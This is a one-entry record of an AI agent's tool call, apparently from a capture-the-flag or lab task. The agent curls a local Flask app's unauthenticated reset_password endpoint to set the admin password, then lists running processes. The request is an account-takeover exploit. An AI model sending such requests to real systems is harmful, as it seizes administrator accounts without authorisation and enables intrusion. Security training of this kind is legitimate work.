# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"curl -s -i --noproxy '*' 'http://127.0.0.1:32933/reset_password?username=admin\u0026newpassword=NewAdmin123%21' | head -c 800; echo; echo '--- ps ---'; ps aux 2\u003e/dev/null | grep -i -E 'flask|app.py|32933' | grep -v grep | head -20","timeout":20},"identifier":"curl_localhost_reset"}
```

